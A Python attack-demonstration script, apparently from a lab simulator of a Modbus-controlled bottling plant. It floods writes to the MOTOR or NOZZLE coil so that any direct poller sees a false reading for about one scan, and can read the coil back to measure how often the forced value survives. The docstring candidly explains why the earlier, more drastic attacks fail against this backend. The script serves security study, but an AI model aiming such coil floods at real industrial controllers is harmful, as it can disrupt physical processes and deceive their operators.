#!/usr/bin/env python
"""Replaces the original attacks/move_and_fill.py and stop_and_fill.py.

Those scripts faked CONTACT/LEVEL to make the plant behave physically
incorrectly (fill while moving, overflow, etc). That's not possible
against this backend: LEVEL/CONTACT are genuine Discrete Inputs (no
Modbus write function code even targets them), and forcing MOTOR/NOZZLE
directly turns out NOT to substitute for it either — verified
(ARCHITECTURE.md §9, 2026-09-11) that worldSim.advance() only ever runs
off the value softPlc.tick() just freshly computed, never off a value
force-written mid-scan. A bottle fills to completion on schedule no
matter how fast you flood MOTOR/NOZZLE here.

What this script demonstrates instead — a real, narrower effect: forcing
a Coil DOES land in the register store immediately, so anything polling
that Coil directly over Modbus (not this simulator's own WebSocket
frontend, which never reads Modbus) can be fed a false reading for up to
one scan interval (~100ms) per write. Run with --verify to see this: the
script writes the forced value then immediately reads it back, and
separately reports how often the PLC's own next scan had already
corrected it before the read landed.
"""

import argparse
import time

from common import MOTOR, NOZZLE, UNIT_ID, connect

TAGS = {"motor": MOTOR, "nozzle": NOZZLE}


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=502)
    parser.add_argument("--tag", choices=TAGS.keys(), default="motor")
    parser.add_argument(
        "--value", choices=["on", "off"], default="on", help="forced value to hold"
    )
    parser.add_argument(
        "--verify",
        action="store_true",
        help="read the coil back after each write and report how often the forced value was still visible",
    )
    args = parser.parse_args()

    address = TAGS[args.tag]
    value = args.value == "on"

    client = connect(args.host, args.port)
    print(
        f"Flooding {args.tag.upper()}={value} on {args.host}:{args.port} "
        f"(Ctrl+C to stop)..."
    )

    writes = 0
    seen_forced = 0
    last_report = time.monotonic()
    try:
        while True:
            client.write_coil(address, value, slave=UNIT_ID)
            writes += 1
            if args.verify:
                rr = client.read_coils(address, count=1, slave=UNIT_ID)
                if rr.bits[0] == value:
                    seen_forced += 1
                now = time.monotonic()
                if now - last_report >= 1.0:
                    pct = 100 * seen_forced / writes
                    print(
                        f"  {writes} writes sent; forced value still visible on "
                        f"readback {pct:.0f}% of the time (the rest: the PLC's "
                        f"own scan had already corrected it back)"
                    )
                    last_report = now
    except KeyboardInterrupt:
        pass
    finally:
        client.close()


if __name__ == "__main__":
    main()
